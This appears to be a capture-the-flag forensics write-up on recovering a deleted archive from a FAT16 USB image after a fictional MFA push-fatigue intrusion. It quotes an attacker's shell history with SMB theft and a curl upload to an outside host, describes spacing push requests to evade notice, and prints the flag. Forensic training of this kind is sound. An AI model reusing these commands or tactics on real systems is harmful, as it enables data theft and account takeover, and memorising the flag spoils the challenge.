# mfa-fatigue

## Category
Forensics

## Summary
An attacker (`serey`) compromised contractor account `piseth.nhem@mrl-logistics.example` via an Okta Verify MFA push-fatigue attack from VPS `203.0.113.91` (approved on attempt #19 at `01:12`), pivoted onto the GlobalConnect VPN (`10.20.8.57`), harvested the `MRL\svc_fs_sync` service account password from `\\fs02\it$\scripts\nightly_sync.ps1` (stored reversed and Base64-encoded), used `smbclient` to steal `AP_vendor_master_2026Q3.csv` from `//10.20.4.12/finance/ap/exports`, encrypted it alongside `README.txt` into `ap_export.zip` using the service password (`Mrl!Sync#2026-Q4*fs02`), exfiltrated it, and deleted the local copy on the FAT16 USB drive (`serey_usb.dd`). Carving the deleted `ap_export.zip` from the FAT16 image and decrypting it with the recovered service password yields the stolen vendor master CSV and the flag in `README.txt`.

## Steps
1. **Unpack the evidence archive:** Extract `mfa-fatigue.7z` to obtain `evidence/serey_usb.dd` (a 16 MiB FAT16 disk image labeled `SEREY_USB`).
2. **Enumerate the filesystem (`fls -r serey_usb.dd`):**
   - `tools/push_spam_notes.txt`: Notes on spacing Okta Verify push requests `> 30s` apart so denials/timeouts look like retries.
   - `notes.docx`: Attack timeline showing push spam from `203.0.113.91` against `piseth.nhem@mrl-logistics.example` starting at `21/10 01:00`, approved on try #19 at `01:12`, SAML login to GlobalConnect VPN (`10.20.8.57`), discovery of `scripts\nightly_sync.ps1` on the contractor-readable `it$` share, and plan to zip the AP vendor master with the service password and delete the local copy.
   - `.bash_history`: Shows the exact exfiltration commands run on `/media/serey/SEREY_USB`:
     ```bash
     smbclient //10.20.4.12/finance -U 'MRL\svc_fs_sync' -c 'cd ap\exports; get AP_vendor_master_2026Q3.csv'
     zip -P "$SYNC_PW" ap_export.zip README.txt AP_vendor_master_2026Q3.csv
     curl -s -T ap_export.zip https://t0x1cg.github.io/drop/ap_export.zip
     rm README.txt AP_vendor_master_2026Q3.csv ap_export.zip
     ```
   - `loot/it_scripts_backup.zip`: Contains `scripts/nightly_sync.ps1` and `scripts/inventory.ps1`.
   - `ap_export.zip` (deleted, inode `11` / cluster `8` at offset `0xf800`, 961 bytes).
3. **Recover the service account password:** In `scripts/nightly_sync.ps1`, the password for `MRL\svc_fs_sync` is derived by reversing `$c = 'yAzcmpCNR1iNyAjMjMmb5NVIsJXT'` and Base64-decoding it:
   ```text
   Mrl!Sync#2026-Q4*fs02
   ```
4. **Carve and decrypt `ap_export.zip`:** Recover the deleted `ap_export.zip` via `tsk_recover` (or directly from FAT16 cluster 8 at offset `0xf800`) and extract `README.txt` and `AP_vendor_master_2026Q3.csv` using password `Mrl!Sync#2026-Q4*fs02`. `README.txt` contains the incident proof flag.

## Reproduce
```bash
python3 AICACTF2026/forensics/solve.py
```

## Flag
`AICA{m4nu4l_0r_AI_sk1lls}`
